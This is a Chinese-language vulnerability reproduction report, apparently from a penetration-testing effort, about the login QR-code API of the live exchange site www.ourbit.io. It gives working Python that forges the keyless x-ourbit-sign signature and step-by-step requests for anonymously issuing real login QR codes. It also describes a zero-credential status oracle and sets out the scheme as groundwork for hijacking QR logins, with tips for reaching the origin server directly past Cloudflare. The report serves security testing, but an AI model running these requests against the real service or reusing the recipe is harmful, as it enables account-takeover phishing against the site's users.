# Ourbit /ucenter/api/login/qrcode/* 签名门无密钥可自算：匿名无限签发登录二维码 + 状态 oracle

## 0. 结论

`POST /ucenter/api/login/qrcode/generate` 的所谓安全门 `x-ourbit-sign` 是一个**完全无密钥的公开算式**：

```
x-ourbit-sign = md5( nonce + WHG(body) + md5(uid + nonce).substr(7) )
WHG(JSON body) = 按 key 字母序排序的 "k=v" 以 & 连接
uid            = 空（未登录）时该中间项退化为 md5(nonce) 的 substr(7)
```

任何匿名者本地现算即可通过门，换到真实登录二维码。因此：

1. `generate` 对全世界开放：零 Cookie、零凭据、无频控（实测 25 连发 9.9s 全 200 code:0）。
2. `check` 变成**零凭据的二维码状态 oracle**：存在未扫 → `state:NEW`；不存在/过期 → `code:12100`。
3. 为「诱导他人扫我方生成的二维码 → 其确认后我方会话被认证为该用户」的 QR 登录劫持链提供前置（**需受害者交互，本轮未实测到取得会话**）。

定性要点：签名**是真实校验的**（随机 sign 被拒），缺陷是"算式无密钥"，不是"校验缺失"。响应 `code:33333 "Parameter error"` 是签名门与参数绑定层共用的兜底码，极易被误读成"契约不对/被墙"。

## 1. 前置条件

- 零账号、零 Cookie、零 token（`ucenter-token`、`luminex-uid`、`OURBIT-TOKEN` 均可缺失）。
- 必须 `curl --noproxy '*'`（该域对平台 mitmproxy 出口 TLS 断连 —— 走代理会得到全阴性假结论）。
- 固定头：`content-type: application/json`、`accept: application/json`、`language: en-US`。
- 串行 ≥3s；CF 前置下 generate 实测 25 连发无 429，但仍建议克制。

## 2. 签名计算（Python，无需任何密钥）

```python
import hashlib, json, time

def whg(obj):
    # 按 key 排序，k=v 用 & 连接；值取 JSON 序列化后的字面量
    return "&".join(f"{k}={obj[k]}" for k in sorted(obj))

def sign(nonce: str, body: dict, uid: str = "") -> str:
    mid = hashlib.md5((uid + nonce).encode()).hexdigest()[7:]   # JS substr(7) == 从索引 7 截到末尾
    return hashlib.md5((nonce + whg(body) + mid).encode()).hexdigest()
```

> 对 generate / binding / check 三种不同 content-type 的真实样本各验一次均命中。若某次不命中，先核对 `WHG` 的排序规则与值的字面量形式（数字 `0` 不带引号、字符串原样），再用浏览器 Network 面板里的一条真样本反推。

## 3. 复现步骤

### ① 基线：确认路由已注册、且方法分支先于鉴权

```http
GET /ucenter/api/login/qrcode/generate HTTP/2
Host: www.ourbit.io
Accept: application/json
```

→ `200 | 71B | {"success":false,"code":500,"msg":"Request method 'GET' not supported"}`

（避免把 S3/SPA 兜底壳当业务响应。）

### ② 关键证伪基线：合法 body 但**不带签名头**被拒

```http
POST /ucenter/api/login/qrcode/generate HTTP/2
Host: www.ourbit.io
content-type: application/json
accept: application/json
language: en-US
device-id: <任意32hex>

{"deviceId":"<任意32hex>","requestId":"1794538064737.GjhXVX","timeZoneOffset":0}
```

→ `200 | 54B | {"success":false,"code":33333,"msg":"Parameter error"}`

### ③ 主体：匿名现算签名 → 拿到真实二维码

```http
POST /ucenter/api/login/qrcode/generate HTTP/2
Host: www.ourbit.io
content-type: application/json
accept: application/json
language: en-US
device-id: <任意32hex>
x-ourbit-nonce: <当前毫秒时间戳>
x-ourbit-sign: md5( nonce + "deviceId=<dev>&requestId=<rid>&timeZoneOffset=0" + mid )

{"deviceId":"<任意32hex>","requestId":"<毫秒时间戳>.<6位随机>","timeZoneOffset":0}
```

→ `200 | 92B | {"success":true,"code":0,"data":{"qrCode":"<32hex>","timeout":120}}`

响应头只有 `set-cookie: __cf_bm`（Cloudflare 自有），**无** `OURBIT-TOKEN` / `u_id`。

### ④ 决定性对照：签名不是「任意非空即过」

同 body、同 nonce，仅把 `x-ourbit-sign` 换成随机 32 位 hex：

→ `200 | 54B | {"success":false,"code":33333,"msg":"Parameter error"}`

⇒ 门是真实校验，绕过方式是"算式无需密钥"。

### ⑤ check 作为零凭据状态 oracle

```http
POST /ucenter/api/login/qrcode/check HTTP/2
Host: www.ourbit.io
content-type: application/x-www-form-urlencoded
device-id: <与生成时**不同**的另一个 32hex>
（无 Cookie）
x-ourbit-nonce: <ts>
x-ourbit-sign: md5( nonce + "qrCode=<上一步 qrCode>" + mid )

qrCode=<上一步拿到的 qrCode>
```

→ `200 | 48B | {"success":true,"code":0,"data":{"state":"NEW"}}`

对不存在/篡改的 id（随机 32hex、`"0"*32`、`deadbeef`*4、`-1`、`0`、空串、真 id 改 1 位）：

→ `200 | 77B | {"success":false,"code":12100,"msg":"Login failed. The QR code has expired."}`

二值互斥、稳定可复现 ⇒ 二维码存在性 oracle。换 deviceId 头 / 不带 device 头 / 换 Cookie / 加 `ucenter-token` / `Ucenter-Via: APP|TG` 结果均为 `state:NEW`（无分层）。

## 4. 判据速查

| 观察 | 判定 |
|---|---|
| 200 / 92B `code:0` + `data.qrCode` | 签名门通过，**匿名即得有效登录二维码** |
| 200 / 54B `code:33333 "Parameter error"` | 签名门/参数绑定层兜底。**不是**"契约不对"、不是"被墙" |
| 200 / 48B `{"state":"NEW"}` | 该 qrCode 存在且未扫/未确认 |
| 200 / 77B `code:12100` | 该 qrCode 不存在或已过期 |
| 200 / 71B `code:500` GET not supported | 路由已注册、方法分支先于鉴权（基线） |

## 5. 阴性边界（不要夸大）

- **不能跳过扫码**：`binding` 的 DTO 只绑定 `{qrCode, deviceId, requestId}`，投 8 类身份/状态注入（uid、token、state=CONFIRM/SCAN、type/action、ucenterToken+accessToken、scan/scanned/confirmed）全部 `200/54B 33333`。
- `qrCode` 不可由客户端指定（generate 里带 qrCode → 33333），且为 UUIDv4（122 位随机），不可预测、不可枚举。
- APP 侧确认端点族（`/login/qrcode/{scan,confirm,login,agree,authorize,app_confirm,...}` 28 个候选）全部 401/0B 或 S3 兜底，无一注册。
- 因此「诱导受害者扫码」链路只是**机理上成立**，需要受害者交互；本轮**未取得任何会话**，未突破权限。

## 6. 失败时的常见原因

- **全阴性 / TLS EOF / 连接重置**：走了平台 mitm 代理。必须 `--noproxy '*'`；或用 `--resolve www.ourbit.io:443:<源站IP>` 打源站通道（本域曾实测 CF 与源站 openresty 双通道均可复现）。
- **一直 33333**：签名算错。常见原因：`WHG` 未按 key 排序、数字值被加了引号、`nonce` 与请求头里的 `x-ourbit-nonce` 不一致、漏了 `md5(uid+nonce).substr(7)` 尾项。
- **拿到 200 但没 qrCode**：可能命中 CF 拦截页；先跑第 ① 步基线确认打到了应用。
- **check 恒 12100**：qrCode 拼错或已超 120s（timeout=120）。

## 7. 影响与后续方向

已成立：匿名可无限签发有效登录二维码；check 成为零凭据二维码状态 oracle（可判定任意 id 存在/过期）。
未成立：未取得会话；不能免受害者交互自确认。
若后续拿到 APP 侧确认端点真实契约（非 HTTP 面，可能在 WS/私有协议），本条可从 medium 升级为 QR 登录劫持。